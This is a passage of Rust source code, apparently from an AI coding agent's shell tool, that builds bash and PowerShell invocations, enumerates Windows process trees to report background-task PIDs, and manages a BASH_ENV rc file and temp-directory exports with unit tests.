                "askpass" | "non-interactive" | "stdin" => return true,
                _ => continue,
            }
        } else if let Some(short) = tok.strip_prefix('-') {
            if short.is_empty() {
                break; // lone "-" is not an option
            }
            if short.contains('A') || short.contains('n') || short.contains('S') {
                return true;
            }
            if short
                .chars()
                .last()
                .is_some_and(|l| ARG_TAKING.contains(&l))
            {
                tokens.next(); // consume this option's argument
            }
        } else {
            break; // first non-option token = the command
        }
    }
    false
}

fn powershell_encoded_command(command: &str) -> String {
    let utf16_le: Vec<u8> = command.encode_utf16().flat_map(u16::to_le_bytes).collect();
    base64::engine::general_purpose::STANDARD.encode(utf16_le)
}

/// All descendants of `root` as `(pid, parent, exe name)` rows (BFS over a Toolhelp
/// snapshot, depth-bounded so a re-parenting process cannot spin this). The wrapper
/// shell is excluded: MSYS `kill` cannot signal it (foreign session), so it is only
/// ever reported as the `taskkill /F /T` tree-kill root.
#[cfg(target_os = "windows")]
fn windows_descendant_rows(root: u32) -> Vec<(u32, u32, String)> {
    use windows_sys::Win32::Foundation::{CloseHandle, HANDLE, INVALID_HANDLE_VALUE};
    use windows_sys::Win32::System::Diagnostics::ToolHelp::{
        CreateToolhelp32Snapshot, Process32FirstW, Process32NextW, PROCESSENTRY32W,
        TH32CS_SNAPPROCESS,
    };

    /// Closes the snapshot handle on every exit path (including early returns).
    struct Snapshot(HANDLE);
    impl Drop for Snapshot {
        fn drop(&mut self) {
            unsafe { CloseHandle(self.0) };
        }
    }

    let snapshot = unsafe { CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0) };
    if snapshot == INVALID_HANDLE_VALUE {
        return Vec::new();
    }
    let snapshot = Snapshot(snapshot);

    let mut entry: PROCESSENTRY32W = unsafe { std::mem::zeroed() };
    entry.dwSize = std::mem::size_of::<PROCESSENTRY32W>() as u32;
    let mut rows: Vec<(u32, u32, String)> = Vec::new();
    let mut more = unsafe { Process32FirstW(snapshot.0, &mut entry) } != 0;
    while more {
        let len = entry
            .szExeFile
            .iter()
            .position(|c| *c == 0)
            .unwrap_or(entry.szExeFile.len());
        rows.push((
            entry.th32ProcessID,
            entry.th32ParentProcessID,
            String::from_utf16_lossy(&entry.szExeFile[..len]),
        ));
        more = unsafe { Process32NextW(snapshot.0, &mut entry) } != 0;
    }

    let mut found: Vec<(u32, u32, String)> = Vec::new();
    let mut frontier = vec![root];
    for _ in 0..4 {
        let mut next: Vec<u32> = Vec::new();
        for (pid, parent, name) in &rows {
            if frontier.contains(parent) && *pid != root && !found.iter().any(|(p, _, _)| p == pid)
            {
                found.push((*pid, *parent, name.clone()));
                next.push(*pid);
            }
        }
        if next.is_empty() {
            break;
        }
        frontier = next;
    }
    found
}

/// The workload processes worth reporting: the LEAVES among the descendants — the
/// server/worker itself (python/node/…), not the inner shells that merely wait on it.
/// Killing a leaf unwinds the wrapper (verified: the wrapper exits once its child
/// dies), while killing an inner shell would orphan the real workload.
/// Console hosts are dropped: Windows spawns `conhost.exe`/`OpenConsole.exe` as children
/// of a console app, and they are never the user's workload.
/// Only the Windows reporting path calls this; the unit tests cover it everywhere.
#[cfg_attr(not(target_os = "windows"), allow(dead_code))]
fn workload_leaves(rows: &[(u32, u32, String)]) -> Vec<(u32, String)> {
    rows.iter()
        .filter(|(pid, _, _)| !rows.iter().any(|(_, parent, _)| parent == pid))
        .filter(|(_, _, name)| {
            let name = name.to_ascii_lowercase();
            name != "conhost.exe" && name != "openconsole.exe"
        })
        .map(|(pid, _, name)| (*pid, name.clone()))
        .collect()
}

/// `ps -W` rows are `PID PPID PGID WINPID TTY UID STIME COMMAND`; the WINPID → MSYS
/// pid map is what lets the report print an id that Git Bash's `kill` can actually
/// signal. Pure so it is unit-tested against a real capture from this platform.
#[cfg_attr(not(target_os = "windows"), allow(dead_code))]
fn parse_ps_w_ids(text: &str) -> std::collections::HashMap<u32, u32> {
    let mut map = std::collections::HashMap::new();
    for line in text.lines() {
        let cols: Vec<&str> = line.split_whitespace().collect();
        if cols.len() < 4 || cols[0] == "PID" {
            continue;
        }
        if let (Ok(pid), Ok(winpid)) = (cols[0].parse::<u32>(), cols[3].parse::<u32>()) {
            map.insert(winpid, pid);
        }
    }
    map
}

/// Resolve Git-Bash pids for `winpids` with ONE `ps -W` spawn (MSYS keeps its own pid
/// namespace, so the mapping can only be read from inside a shell). Best-effort: any
/// failure degrades to `WinPID`-only reporting, never to a wrong id.
#[cfg(target_os = "windows")]
async fn msys_pids_for(winpids: &[u32]) -> std::collections::HashMap<u32, u32> {
    if winpids.is_empty() || detect_windows_bash().is_none() {
        return std::collections::HashMap::new();
    }
    let Ok(mut cmd) = build_command("ps -W", ShellMode::Default) else {
        return std::collections::HashMap::new();
    };
    crate::process_utils::suppress_console_window(&mut cmd);
    cmd.stdin(std::process::Stdio::null()).kill_on_drop(true);
    let Ok(out) = cmd.output().await else {
        return std::collections::HashMap::new();
    };
    if !out.status.success() {
        return std::collections::HashMap::new();
    }
    parse_ps_w_ids(&String::from_utf8_lossy(&out.stdout))
        .into_iter()
        .filter(|(winpid, _)| winpids.contains(winpid))
        .collect()
}

/// Does something ACCEPT a TCP connection on `127.0.0.1:port`? A cheap, portable readiness
/// probe for a just-started background service: connect + immediate close (no bytes are
/// sent, so an HTTP server logs no request). A negative result is reported as an
/// observation, not a failure — services may bind only a specific interface.
async fn port_accepts_loopback(port: u16) -> bool {
    let addr = std::net::SocketAddr::from(([127, 0, 0, 1], port));
    matches!(
        tokio::time::timeout(
            std::time::Duration::from_millis(300),
            tokio::net::TcpStream::connect(addr),
        )
        .await,
        Ok(Ok(_))
    )
}

/// Model-facing PID block for a background task.
///
/// Printing ONE number without its semantics is what made the old report
/// untrustworthy (`kill <pid>` → "No such process"; `taskkill /F /PID` → orphan).
/// Windows therefore prints the wrapper shell's `WinPID` (also shown in
/// `[Active Background Tasks]` and used by `taskkill /F /T`) together with each
/// workload's MSYS / Windows IDs so `PID:` and `Stop:` align directly. Unix prints
/// the process-group recipe (the wrapper leads it).
fn render_background_pid_block(
    wrapper_winpid: u32,
    workloads: &[(u32, Option<u32>, String)],
) -> String {
    if !cfg!(windows) {
        return format!(
            "PID: {wrapper_winpid} (process-group leader)\nStop: `kill -TERM -{wrapper_winpid}` (whole process group)"
        );
    }
    if workloads.is_empty() {
        return format!(
            "PID: WinPID {wrapper_winpid} (wrapper shell — no child process attributed yet)\n\
             Stop: `taskkill /F /T /PID {wrapper_winpid}` (wrapper shell, whole tree)"
        );
    }
    const SHOWN: usize = 3;
    let shown = &workloads[..workloads.len().min(SHOWN)];
    let mut pid_line = format!("PID: WinPID {wrapper_winpid} (wrapper shell); workload: ");
    for (index, (winpid, msys, name)) in shown.iter().enumerate() {
        if index > 0 {
            pid_line.push_str(", ");
        }
        match msys {
            Some(msys) => {
                pid_line.push_str(&format!("{msys} (Git Bash) / WinPID {winpid} ({name})"))
            }
            None => pid_line.push_str(&format!("WinPID {winpid} ({name})")),
        }
    }
    if workloads.len() > SHOWN {
        pid_line.push_str(&format!(" (+{} more)", workloads.len() - SHOWN));
    }
    let kill_ids: Vec<String> = shown
        .iter()
        .filter_map(|(_, msys, _)| msys.map(|m| m.to_string()))
        .collect();
    let stop_line = if kill_ids.is_empty() {
        format!("Stop: `taskkill /F /T /PID {wrapper_winpid}` (wrapper shell, whole tree)")
    } else {
        format!(
            "Stop: `kill {}` (Git Bash) or `taskkill /F /T /PID {wrapper_winpid}` (wrapper shell, whole tree)",
            kill_ids.join(" ")
        )
    };
    format!("{pid_line}\n{stop_line}")
}

/// Export shell-agnostic, OS-resolved special directories so tools and native
/// programs invoked from the shell agree on one real path (cross-platform).
///
/// Temp (`TMPDIR`/`TMP`/`TEMP`):
/// - Windows/MSYS: MSYS path-argument conversion is disabled elsewhere (the `/flags`
///   hardening in the Windows `build_command`), so a POSIX `/tmp/...` passed to a
///   native tool (git.exe/node.exe) is mis-resolved by Win32 as `<drive>:\tmp\...`
///   and fails with "No such file". We export the real temp dir in a WINDOWS-NATIVE,
///   forward-slash form (`C:/Users/.../Temp`), so `"$TMPDIR/x"` works verbatim in
///   bash AND native tools with no conversion.
/// - POSIX: `std::env::temp_dir()` is already `/tmp`-style; exporting it honors a
///   custom `TMPDIR` (e.g. sandboxes) instead of hardcoding `/tmp`.
///
/// Desktop (`DESKTOP`): the real desktop via the OS Known Folder API on Windows
/// (`dirs::desktop_dir()` → registry-backed `SHGetKnownFolderPath(FOLDERID_Desktop)`),
/// with `User Shell Folders\Desktop` as the direct-registry fallback, so a relocated /
/// OneDrive-redirected desktop is honored instead of assuming `%USERPROFILE%\Desktop`.
/// Native forward-slash form; skipped when unresolved or empty.
///
/// The values come from `crate::special_dirs` — the SAME source the built-in tools'
/// `$VAR` path expansion uses (`pathutil::resolve_path`), so a shell child and a
/// `read`/`grep`/`glob`/`edit` call can no longer disagree about `$TMPDIR`/`$DESKTOP`.
fn apply_shell_env(cmd: &mut tokio::process::Command) {
    // Prevent toolchains from spawning resident telemetry helpers that inherit
    // the Bash Job and outlive the command (MSVC link/cl spawns `vctip.exe` for
    // up to ~15 minutes; `mspdbsrv.exe` / dotnet/vcpkg have similar helpers).
    // VSCMD_SKIP_SENDTELEMETRY is read directly by cl/link/VsDevCmd (also used by
    // LibreOffice/Chromium CI). These are child-only env vars.
    cmd.env("VSCMD_SKIP_SENDTELEMETRY", "1");
    cmd.env("DOTNET_CLI_TELEMETRY_OPTOUT", "1");
    cmd.env("VCPKG_DISABLE_METRICS", "1");
    cmd.env("POWERSHELL_TELEMETRY_OPTOUT", "1");
    for name in ["TMPDIR", "TMP", "TEMP", "DESKTOP"] {
        let Some(dir) = crate::special_dirs::lookup(name) else {
            continue;
        };
        if let Some(value) = native_dir_env_value(&dir) {
            cmd.env(name, value);
        }
    }

    // A second, NATIVE form under names MSYS does NOT rewrite. Experimentally verified:
    // `MSYS2_ENV_CONV_EXCL` cannot stop the name-based conversion of TMPDIR/TMP/TEMP (a
    // native parent spawning bash always yields the `/tmp` view), while an unknown name
    // survives verbatim (`TMPDIR_WIN=F:/temp` → `F:/temp` inside bash). Native programs
    // that receive a PATH ARGUMENT need this form:
    // `python --directory "$TMPDIR_WIN/app"`.
    #[cfg(windows)]
    for (handle, source) in [("TMPDIR_WIN", "TMPDIR"), ("DESKTOP_WIN", "DESKTOP")] {
        let Some(dir) = crate::special_dirs::lookup(source) else {
            continue;
        };
        if let Some(value) = native_dir_env_value(&dir) {
            cmd.env(handle, value);
        }
    }
}

/// Name of the rc file every bash child sources (`BASH_ENV`) and of the variable carrying
/// the user's previous `BASH_ENV` so ours chains instead of clobbering it.
const SHELL_ENV_RC_FILE: &str = "jeikcode-shell-env.sh";
const USER_BASH_ENV_VAR: &str = "JEIKCODE_USER_BASH_ENV";

/// MSYS rewrites `TMPDIR`/`TMP`/`TEMP` into its POSIX view when a NATIVE parent starts a
/// bash child — by variable NAME, and `MSYS2_ENV_CONV_EXCL` cannot stop it (verified on
/// this platform), so whatever we export in the environment arrives as `/tmp`.
///
/// Re-exporting the native values from INSIDE the shell is the fix: bash sources
/// `BASH_ENV` before running `-c`, and MSYS does not touch anything the runtime evaluates.
/// Verified end to end: after this rc runs, `"$TMPDIR"` is `F:/temp` and a native program
/// (`powershell Test-Path $env:TMPDIR`) resolves it — so `python --directory "$TMPDIR/app"`
/// works without the model having to know any extra variable name.
const SHELL_ENV_RC: &str = "\
# JeikCode shell env — sourced via BASH_ENV before every `bash -c` (see bash.rs).\n\
if [ -z \"${_JEIKCODE_SHELL_ENV_SOURCING:-}\" ] && [ -n \"$JEIKCODE_USER_BASH_ENV\" ] && [ -r \"$JEIKCODE_USER_BASH_ENV\" ]; then\n\
  export _JEIKCODE_SHELL_ENV_SOURCING=1\n\
  . \"$JEIKCODE_USER_BASH_ENV\"\n\
  unset _JEIKCODE_SHELL_ENV_SOURCING\n\
fi\n\
: \"${TMPDIR_WIN:=$TMPDIR}\"\n\
export TMPDIR=\"$TMPDIR_WIN\" TMP=\"$TMPDIR_WIN\" TEMP=\"$TMPDIR_WIN\"\n\
if [ -n \"$DESKTOP_WIN\" ]; then export DESKTOP=\"$DESKTOP_WIN\"; fi\n\
";

/// 判断路径是否指向 JeikCode 自动生成的 `jeikcode-shell-env.sh.<pid>` 脚本。
/// 同时兼容 Win32 路径与 MSYS2 转换后的 POSIX 路径，避免嵌套调用时把外层 rc 误认成用户 `BASH_ENV`。
#[cfg_attr(not(windows), allow(dead_code))]
fn is_jeikcode_shell_env_rc(path: &std::ffi::OsStr) -> bool {
    let raw = path.to_string_lossy();
    let basename = raw.rsplit(['\\', '/']).next().unwrap_or("");
    let lower = basename.to_ascii_lowercase();
    if lower == SHELL_ENV_RC_FILE {
        return true;
    }
    lower
        .strip_prefix(SHELL_ENV_RC_FILE)
        .and_then(|rest| rest.strip_prefix('.'))
        .is_some_and(|digits| !digits.is_empty() && digits.bytes().all(|b| b.is_ascii_digit()))
}

/// 解析应当串联执行的用户级 `BASH_ENV` 路径，剔除嵌套 JeikCode 进程遗留的 rc 路径以防自递归死循环。
#[cfg_attr(not(windows), allow(dead_code))]
fn resolve_chained_user_bash_env<'a>(
    existing_bash_env: Option<&'a std::ffi::OsStr>,
    existing_user_bash_env: Option<&'a std::ffi::OsStr>,
) -> Option<&'a std::ffi::OsStr> {
    if let Some(existing) = existing_bash_env.filter(|v| !v.is_empty()) {
        if !is_jeikcode_shell_env_rc(existing) {
            return Some(existing);
        }
    }
    existing_user_bash_env
        .filter(|v| !v.is_empty())
        .filter(|v| !is_jeikcode_shell_env_rc(v))
}

#[cfg(windows)]
fn apply_bash_env_rc_with_inherited(
    cmd: &mut tokio::process::Command,
    rc: &std::path::Path,
    existing_bash_env: Option<&std::ffi::OsStr>,
    existing_user_bash_env: Option<&std::ffi::OsStr>,
) {
    match resolve_chained_user_bash_env(existing_bash_env, existing_user_bash_env) {
        Some(user_rc) if user_rc != rc.as_os_str() => {
            cmd.env(USER_BASH_ENV_VAR, user_rc);
        }
        _ => {
            // 显式清理，防止继承自旧版外层进程的被污染 `JEIKCODE_USER_BASH_ENV` 继续触发自引用。
            cmd.env_remove(USER_BASH_ENV_VAR);
        }
    }
    cmd.env("BASH_ENV", rc);
}

/// Install the rc file and point `BASH_ENV` at it (best-effort: any failure degrades to the
/// previous behavior — the MSYS view — with `$TMPDIR_WIN` still available as a handle).
///
/// The file is PID-suffixed and written exactly ONCE per process ([`Once`]): tool shells are
/// spawned from many threads (and many shells), and a child must never source a half-written
/// rc — one writer per file and one write per process removes that window entirely.
/// A missing file simply leaves `BASH_ENV` unset (bash would otherwise print a load error).
#[cfg(windows)]
fn apply_bash_env_rc(cmd: &mut tokio::process::Command) {
    use std::sync::Once;

    static INSTALL: Once = Once::new();
    let rc =
        crate::special_dirs::temp_dir().join(format!("{SHELL_ENV_RC_FILE}.{}", std::process::id()));
    INSTALL.call_once(|| {
        let _ = std::fs::write(&rc, SHELL_ENV_RC);
    });
    if !rc.exists() {
        return;
    }
    let existing_bash_env = std::env::var_os("BASH_ENV");
    let existing_user_bash_env = std::env::var_os(USER_BASH_ENV_VAR);
    apply_bash_env_rc_with_inherited(
        cmd,
        &rc,
        existing_bash_env.as_deref(),
        existing_user_bash_env.as_deref(),
    );
}

#[cfg(test)]
#[test]
fn is_jeikcode_shell_env_rc_matches_win32_msys_and_pid_files() {
    use std::ffi::OsStr;

    assert!(is_jeikcode_shell_env_rc(OsStr::new(
        r"F:\temp\jeikcode-shell-env.sh.31380"
    )));
    assert!(is_jeikcode_shell_env_rc(OsStr::new(
        "/f/temp/jeikcode-shell-env.sh.31380"
    )));
    assert!(is_jeikcode_shell_env_rc(OsStr::new(
        r"C:\TMP\JEIKCODE-SHELL-ENV.SH.9"
    )));
    assert!(is_jeikcode_shell_env_rc(OsStr::new(
        "jeikcode-shell-env.sh"
    )));

    assert!(!is_jeikcode_shell_env_rc(OsStr::new("")));
    assert!(!is_jeikcode_shell_env_rc(OsStr::new(
        r"C:\Users\me\.bashrc"
    )));
    assert!(!is_jeikcode_shell_env_rc(OsStr::new(
        r"F:\temp\jeikcode-shell-env.sh.custom"
    )));
    assert!(!is_jeikcode_shell_env_rc(OsStr::new(
        r"F:\temp\jeikcode-shell-env.sh."
    )));
}

#[cfg(test)]
#[test]
fn resolve_chained_user_bash_env_avoids_nested_jeikcode_recursion() {
    use std::ffi::OsStr;

    let outer_rc = OsStr::new(r"F:\temp\jeikcode-shell-env.sh.100");
    let nested_rc = OsStr::new("/f/temp/jeikcode-shell-env.sh.200");
    let user_rc = OsStr::new("/home/me/.bash_env");

    // 1. Both None
    assert_eq!(resolve_chained_user_bash_env(None, None), None);
    // 2. Normal user BASH_ENV without prior JEIKCODE_USER_BASH_ENV
    assert_eq!(
        resolve_chained_user_bash_env(Some(user_rc), None),
        Some(user_rc)
    );
    // 3. Nested JeikCode rc without user rc -> drops outer rc
    assert_eq!(resolve_chained_user_bash_env(Some(outer_rc), None), None);
    // 4. Nested JeikCode rc with valid user rc -> preserves user rc
    assert_eq!(
        resolve_chained_user_bash_env(Some(outer_rc), Some(user_rc)),
        Some(user_rc)
    );
    // 5. Nested JeikCode rc with poisoned JEIKCODE_USER_BASH_ENV -> drops both
    assert_eq!(
        resolve_chained_user_bash_env(Some(outer_rc), Some(nested_rc)),
        None
    );
    // 6. Explicit user BASH_ENV overrides stale JEIKCODE_USER_BASH_ENV
    assert_eq!(
        resolve_chained_user_bash_env(Some(user_rc), Some(nested_rc)),
        Some(user_rc)
    );
}

#[cfg(all(test, windows))]
#[test]
fn apply_bash_env_rc_purges_poisoned_user_bash_env_and_preserves_user_rc() {
    use std::ffi::OsStr;

    let rc = std::path::Path::new(r"F:\temp\jeikcode-shell-env.sh.999");
    let outer_rc = OsStr::new(r"F:\temp\jeikcode-shell-env.sh.100");
    let user_rc = OsStr::new(r"C:\Users\me\.bash_env");

    let mut poisoned = tokio::process::Command::new("bash");
    apply_bash_env_rc_with_inherited(&mut poisoned, rc, Some(outer_rc), Some(outer_rc));
    let envs: Vec<_> = poisoned.as_std().get_envs().collect();
    assert!(envs
        .iter()
        .any(|(k, v)| *k == "BASH_ENV" && *v == Some(rc.as_os_str())));
    assert!(envs
        .iter()
        .any(|(k, v)| *k == USER_BASH_ENV_VAR && v.is_none()));

    let mut preserved = tokio::process::Command::new("bash");
    apply_bash_env_rc_with_inherited(&mut preserved, rc, Some(outer_rc), Some(user_rc));
    let envs: Vec<_> = preserved.as_std().get_envs().collect();
    assert!(envs
        .iter()
        .any(|(k, v)| *k == "BASH_ENV" && *v == Some(rc.as_os_str())));
    assert!(envs
        .iter()
        .any(|(k, v)| *k == USER_BASH_ENV_VAR && *v == Some(user_rc)));
}

#[cfg(all(test, windows))]
#[tokio::test]
async fn shell_env_rc_reentry_guard_prevents_self_sourcing_hang() {
    let Some(bash) = detect_windows_bash() else {
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let rc_path = dir.path().join("guarded-jeikcode-shell-env.sh");
    std::fs::write(&rc_path, SHELL_ENV_RC).unwrap();

    // 直接制造最坏自引用场景：BASH_ENV 与 JEIKCODE_USER_BASH_ENV 同时指向自身，验证防重入守卫立即阻断死循环
    let mut cmd = tokio::process::Command::new(&bash);
    crate::process_utils::suppress_console_window(&mut cmd);
    cmd.env("BASH_ENV", &rc_path)
        .env(USER_BASH_ENV_VAR, &rc_path)
        .arg("-c")
        .arg("echo ok")
        .stdin(std::process::Stdio::null())
        .kill_on_drop(true);
    let out = tokio::time::timeout(std::time::Duration::from_secs(5), cmd.output())
        .await
        .expect("re-entry guard must prevent bash self-sourcing hang")
        .expect("spawn bash");
    assert!(out.status.success(), "{:?}", out);
    assert_eq!(String::from_utf8_lossy(&out.stdout).trim(), "ok");

    // 正常用户 BASH_ENV 脚本仍能通过 JEIKCODE_USER_BASH_ENV 顺利串联执行
    let user_rc = dir.path().join("user-env.sh");
    std::fs::write(&user_rc, "export JEIKCODE_TEST_USER_RC=loaded\n").unwrap();
    let mut cmd_user = tokio::process::Command::new(&bash);
    crate::process_utils::suppress_console_window(&mut cmd_user);
    cmd_user
        .env("BASH_ENV", &rc_path)
        .env(USER_BASH_ENV_VAR, &user_rc)
        .arg("-c")
        .arg("echo \"$JEIKCODE_TEST_USER_RC\"")
        .stdin(std::process::Stdio::null())
        .kill_on_drop(true);
    let out_user = tokio::time::timeout(std::time::Duration::from_secs(5), cmd_user.output())
        .await
        .expect("user rc bash invocation timed out")
        .expect("spawn bash with user rc");
    assert!(out_user.status.success(), "{:?}", out_user);
    assert_eq!(String::from_utf8_lossy(&out_user.stdout).trim(), "loaded");
}

/// Native forward-slash form of a directory for shell export, without a trailing
/// separator: `"$TMPDIR/x"` must not read `<dir>//x`. Never trims a drive root
/// (`C:/` keeps its slash — `C:` alone is drive-relative).
fn native_dir_env_value(dir: &std::path::Path) -> Option<String> {
    let raw = dir.to_string_lossy();
    let stripped = crate::pathnorm::strip_verbatim(&raw);
    let native = stripped.replace('\\', "/");
    let trimmed = native
        .strip_suffix('/')
        .filter(|rest| !rest.ends_with(':'))
        .unwrap_or(native.as_str());
    (!trimmed.is_empty()).then(|| trimmed.to_owned())
}

/// 导出与配置存储一致的原生路径，供 Git Bash 调用 Windows 程序使用
/// 避免把 /c/... 当作 Win32 路径
#[cfg(windows)]
fn apply_jeikcode_home_win(cmd: &mut tokio::process::Command) {
    // 不沿用外部同名变量，避免解析失败时误用过期路径
    cmd.env_remove("JEIKCODE_HOME_WIN");
    if let Some(value) = crate::special_dirs::jeikcode_home_win()
        .as_deref()
        .and_then(native_dir_env_value)
    {
        cmd.env("JEIKCODE_HOME_WIN", value);
    }
}

#[cfg(all(test, windows))]
#[test]
fn jeikcode_home_win_uses_resolved_config_root() {
    let home = std::env::temp_dir().join("JeikCode 测试 home");
    let _guard = jeikcode_config::test_util::IsolatedHome::at(&home);
    assert_eq!(
        crate::pathutil::resolve_path(
            "$JEIKCODE_HOME_WIN/tools/android-mcp",
            &std::env::temp_dir()
        ),
        home.join("tools/android-mcp")
    );
    let mut cmd = tokio::process::Command::new("bash");
    apply_jeikcode_home_win(&mut cmd);
    let value = cmd
        .as_std()
        .get_envs()
        .find_map(|(key, value)| (key == "JEIKCODE_HOME_WIN").then_some(value).flatten());
    assert_eq!(
        value,
        native_dir_env_value(&home)
            .as_deref()
            .map(std::ffi::OsStr::new)
    );
}

#[cfg(all(test, windows))]
#[test]
fn jeikcode_home_win_rejects_rooted_non_native_override() {
    let _guard = jeikcode_config::test_util::IsolatedHome::at("/home/user/.jeikcode");
    let mut cmd = tokio::process::Command::new("bash");
    apply_jeikcode_home_win(&mut cmd);
    assert!(cmd
        .as_std()
        .get_envs()
        .any(|(key, value)| key == "JEIKCODE_HOME_WIN" && value.is_none()));
}

#[cfg(all(test, windows))]
#[test]
fn jeikcode_home_win_reaches_native_node_without_path_rewriting() {
    let home = std::env::temp_dir().join("JeikCode 测试 home");
    let _guard = jeikcode_config::test_util::IsolatedHome::at(&home);
    let mut cmd = build_command(
        "node -e 'console.log(JSON.stringify([process.argv[1], process.argv[2]]))' \"$JEIKCODE_HOME_WIN/tools/android-mcp\" /DEBUG",
        ShellMode::Default,
    ).expect("构造 shell 命令失败");
    let output = cmd
        .as_std_mut()
        .output()
        .expect("启动 shell 和 Node.js 失败");
    assert!(
        output.status.success(),
        "{}",
        String::from_utf8_lossy(&output.stderr)
    );
    let actual: Vec<String> =
        serde_json::from_slice(&output.stdout).expect("读取 Node.js 输出失败");
    assert_eq!(
        actual,
        vec![
            format!("{}/tools/android-mcp", native_dir_env_value(&home).unwrap()),
            "/DEBUG".to_owned()
        ]
    );
}

fn build_powershell_command(command: &str) -> tokio::process::Command {
    #[cfg(windows)]
    let executable = "powershell.exe";
    #[cfg(not(windows))]
    let executable = "pwsh";
    let mut cmd = tokio::process::Command::new(executable);
    let wrapped = format!(
        "$ProgressPreference = 'SilentlyContinue'; [Console]::OutputEncoding = [System.Text.Encoding]::UTF8; $OutputEncoding = [System.Text.Encoding]::UTF8;\n{}",
        command
    );
    let encoded = powershell_encoded_command(&wrapped);
    cmd.args([
        "-NoLogo",
        "-NoProfile",
        "-NonInteractive",
        "-EncodedCommand",
        &encoded,
    ]);
    apply_shell_env(&mut cmd);
    cmd
}

#[cfg(all(test, windows))]
#[test]
fn build_powershell_command_skips_bash_env() {
    let cmd = build_powershell_command("Write-Output ok");
    assert!(!cmd.as_std().get_envs().any(|(k, _)| k == "BASH_ENV"));
}

/// Detect an available POSIX shell on Unix. Probes for `bash` first (on PATH or standard locations),
/// falling back to `sh` if bash is missing (e.g. Alpine Linux / minimal containers).
#[cfg_attr(windows, allow(dead_code))]
/// True when the resolved POSIX shell executable is bash (supports `-o pipefail`).
fn is_bash_executable(shell: &str) -> bool {
    std::path::Path::new(shell)
        .file_name()
        .and_then(|name| name.to_str())
        .is_some_and(|name| {
            name.eq_ignore_ascii_case("bash") || name.eq_ignore_ascii_case("bash.exe")
        })
}

/// MSYS2 / Git Bash on Windows silently truncates `bash -c "<script>"` around
/// 8 KiB, breaking large heredocs without returning a spawn error. Route scripts
/// above 4 KiB (64 KiB on Unix to avoid `E2BIG`) through a temporary `.sh` file.
#[cfg(windows)]
const POSIX_INLINE_SCRIPT_MAX_BYTES: usize = 4_096;
#[cfg(not(windows))]
const POSIX_INLINE_SCRIPT_MAX_BYTES: usize = 64 * 1024;

struct TempScriptGuard(std::path::PathBuf);

impl TempScriptGuard {
    fn create(command: &str) -> Result<Self, String> {
        let path = std::env::temp_dir().join(format!("jeikcode-cmd-{}.sh", uuid::Uuid::new_v4()));
        std::fs::write(&path, command.as_bytes())
            .map_err(|e| format!("bash: failed to write temp script {}: {e}", path.display()))?;
        Ok(Self(path))
    }

    fn shell_arg(&self) -> String {
        self.0.to_string_lossy().replace('\\', "/")
    }
}

impl Drop for TempScriptGuard {
    fn drop(&mut self) {
        let _ = std::fs::remove_file(&self.0);
    }
}

/// Configure a POSIX shell invocation. Bash enables `pipefail` so pipeline
/// failures propagate upstream exit codes (e.g. `cargo test | tail` → 101)
/// instead of being masked by the last command's 0. `sh`/mksh fall back.
fn configure_posix_shell_command(cmd: &mut tokio::process::Command, shell: &str, command: &str) {
    if is_bash_executable(shell) {
        cmd.arg("-o").arg("pipefail").arg("-c").arg(command);
    } else {
        cmd.arg("-c").arg(command);
    }
}

fn configure_posix_shell_command_with_temp(
    cmd: &mut tokio::process::Command,
    shell: &str,
    command: &str,
    allow_temp_script: bool,
) -> Result<Option<TempScriptGuard>, String> {
    if allow_temp_script && command.len() > POSIX_INLINE_SCRIPT_MAX_BYTES {
        let guard = TempScriptGuard::create(command)?;
        let script_arg = guard.shell_arg();
        if is_bash_executable(shell) {
            cmd.arg("-o").arg("pipefail").arg(script_arg);
        } else {
            cmd.arg(script_arg);
        }
        return Ok(Some(guard));
    }
    configure_posix_shell_command(cmd, shell, command);
    Ok(None)
}

fn detect_unix_shell() -> &'static str {
    use std::sync::OnceLock;
    static SHELL: OnceLock<&'static str> = OnceLock::new();
    *SHELL.get_or_init(|| {
        if std::path::Path::new("/bin/bash").exists()
            || std::path::Path::new("/usr/bin/bash").exists()
            || std::env::var_os("PATH").is_some_and(|p| {
                std::env::split_paths(&p)
                    .any(|dir| dir.join("bash").is_file() || dir.join("bash.exe").is_file())
            })
        {
            "bash"
        } else {
            "sh"
        }
    })
}

#[cfg(unix)]
fn build_command(command: &str, shell_mode: ShellMode) -> Result<tokio::process::Command, String> {
    build_command_with_temp(command, shell_mode, false).map(|(cmd, _)| cmd)
}

#[cfg(unix)]
fn build_command_with_temp(
    command: &str,
    shell_mode: ShellMode,
    allow_temp_script: bool,
) -> Result<(tokio::process::Command, Option<TempScriptGuard>), String> {
    let command = command.replace("\r\n", "\n").replace('\r', "\n");
    if shell_mode == ShellMode::Powershell {
        return Ok((build_powershell_command(&command), None));
    }
    if shell_mode == ShellMode::Cmd {
        return Err("shell=cmd is available only on Windows".to_string());
    }
    // Prefer bash for the bash-isms models emit; the OS PATH resolves it. If bash is
    // absent, fall back to sh so Alpine Linux / minimal containers do not fail with ENOENT.
    // HarmonyOS / OpenHarmony does NOT ship bash — fall back to sh (mksh).
    #[cfg(target_env = "ohos")]
    let shell = "sh";
    #[cfg(not(target_env = "ohos"))]
    let shell = detect_unix_shell();
    let command = crate::process_utils::escape_unquoted_backticks_in_inline_script(&command)
        .unwrap_or(command);
    let (command, inline_envs) = crate::process_utils::extract_inline_scripts_to_env(&command);
    let mut cmd = tokio::process::Command::new(shell);
    for (k, v) in inline_envs {
        cmd.env(k, v);
    }
    let temp_guard =
        configure_posix_shell_command_with_temp(&mut cmd, shell, &command, allow_temp_script)?;
    apply_shell_env(&mut cmd);
    Ok((cmd, temp_guard))
}

// ─── Windows shell compatibility (#882, #883) ────────────────────────────────────
//
// Models (GLM-5.2, Claude, etc.) emit bash-semantic scripts: `$(...)`, `$VAR`, `&&`,
// inline `python -c "..."`, heredocs, `<<<` here-strings, `< <(...)` process substitution.
// The old Windows branch硬走 `cmd.exe /C`, which is NOT a POSIX shell — it silently
// corrupts these constructs: `$` is literal (no expansion), inline Python gets its
// quotes stripped → `SyntaxError: unterminated string literal`, multi-line `git commit
// -m "..."` loses everything after the first newline. The model retries blindly, wasting
// turns + API quota.
//
// Industrial fix: detect bash on Windows (Git Bash / WSL / MSYS2 are common), route
// through `bash -c` to unify with the Unix path. Only when bash is genuinely absent do
// we fall back to cmd.exe — and then we GUARD against unsupported bash constructs so the
// model gets a clear "rewrite for cmd.exe" error instead of silent corruption.

/// `C:\Windows\System32\bash.exe` (and SysWOW64 / Sysnative) is the WSL launcher, NOT a
/// usable POSIX shell here: it runs the command INSIDE the Linux distro — different
